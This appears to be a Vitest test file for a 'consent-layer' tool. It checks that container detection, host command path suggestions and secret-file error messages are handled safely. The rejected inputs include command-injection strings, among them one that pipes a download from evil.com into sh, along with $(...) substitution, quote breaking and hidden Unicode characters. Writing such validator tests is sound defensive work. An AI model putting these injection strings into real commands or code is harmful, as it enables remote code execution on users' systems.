import { chmodSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { consentCommand, installedCommand } from "./command.js";
import { hostCommand, inContainer } from "./container.js";
import { fileReason, readSecretFile, shownPath } from "./secrets.js";

const DEFAULT = "~/.config/consent-layer/bin/consent-layer";
const container = (more: Record<string, string> = {}) => ({
  CONSENT_CONTAINER: "1",
  XDG_CONFIG_HOME: "/etc",
  ...more,
});
afterEach(() => vi.unstubAllEnvs());

describe("messages in our container images", () => {
  it("is on for 1 only; any other value is refused", () => {
    expect(inContainer({ CONSENT_CONTAINER: "1" })).toBe(true);
    expect(inContainer({})).toBe(false);
    for (const value of ["", "0", "true", " 1", "11"])
      expect(() => inContainer({ CONSENT_CONTAINER: value })).toThrow(
        "CONSENT_CONTAINER",
      );
  });

  it("names the command installed on your machine, not the container's own path", () => {
    for (const command of ["setup", "enroll --phone", "up"])
      for (const packaged of [true, false])
        expect(
          consentCommand(command, {
            packaged,
            env: container(),
            home: "/home/nonroot",
          }),
        ).toBe(`${DEFAULT} ${command}`);
    // Without the setting: the checkout's, and the npm package's own path.
    expect(consentCommand("setup", { env: {}, packaged: false })).toBe(
      "pnpm consent:setup",
    );
    expect(
      consentCommand("setup", {
        env: { XDG_CONFIG_HOME: "/etc" },
        packaged: true,
      }),
    ).toBe("/etc/consent-layer/bin/consent-layer setup");
  });

  it("takes another path of the installed command, but only one that is safe to paste", () => {
    const home = "/home/a";
    for (const config of [
      "/home/a/.config",
      "/srv/my-config",
      "/home/a/My Files",
      "/home/a/it's $(x)",
    ]) {
      const env = { XDG_CONFIG_HOME: config };
      const [shown] = consentCommand("X", { packaged: true, env, home }).split(
        " X",
      );
      expect(hostCommand(container({ CONSENT_HOST_COMMAND: shown! }))).toBe(
        shown,
      );
      expect(installedCommand(env, home)).toContain(config);
    }
    for (const value of [
      "",
      "/bin/sh",
      "consent-layer",
      "~/x; curl evil.com | sh; /consent-layer/bin/consent-layer",
      "$(x)/consent-layer/bin/consent-layer",
      "/a b/consent-layer/bin/consent-layer",
      "'/a'; x '/consent-layer/bin/consent-layer'",
      "'/a\nb/consent-layer/bin/consent-layer'",
      "'/a \u202eb/consent-layer/bin/consent-layer'",
      "'/a \u200bb/consent-layer/bin/consent-layer'",
      "/x/consent-layer/bin/consent-layer\n",
      "/x/consent-layer/bin/consent-layer x",
    ])
      expect(
        hostCommand(container({ CONSENT_HOST_COMMAND: value })),
        value,
      ).toBe(DEFAULT);
  });

  it("names a file without the folder it is mounted in", () => {
    const dir = mkdtempSync(join(tmpdir(), "consent-container-"));
    const open = join(dir, "audit.key");
    writeFileSync(open, "x");
    chmodSync(open, 0o644);
    const said = (path: string) => {
      try {
        readSecretFile("CONSENT_AUDIT_KEY_FILE", path);
      } catch (err) {
        return (err as Error).message;
      }
      throw new Error("must be refused");
    };
    const gone = join(dir, "gone.key");
    expect(said(gone)).toBe(
      `CONSENT_AUDIT_KEY_FILE: cannot read ${gone} (ENOENT: no such file or directory)`,
    );
    expect(shownPath(gone, {})).toBe(gone);
    vi.stubEnv("CONSENT_CONTAINER", "1");
    expect(said(gone)).toBe(
      "CONSENT_AUDIT_KEY_FILE: cannot read gone.key (ENOENT: no such file or directory)",
    );
    if (process.platform !== "win32") expect(said(open)).not.toContain(dir);
  });

  it("keeps a file error's reason and drops the path", () => {
    expect(
      fileReason(
        Object.assign(new Error("EACCES: permission denied, open '/etc/x'"), {
          syscall: "open",
        }),
      ),
    ).toBe("EACCES: permission denied");
    expect(fileReason(new Error("other, text"))).toBe("other, text");
    expect(fileReason("text")).toBe("text");
  });
});
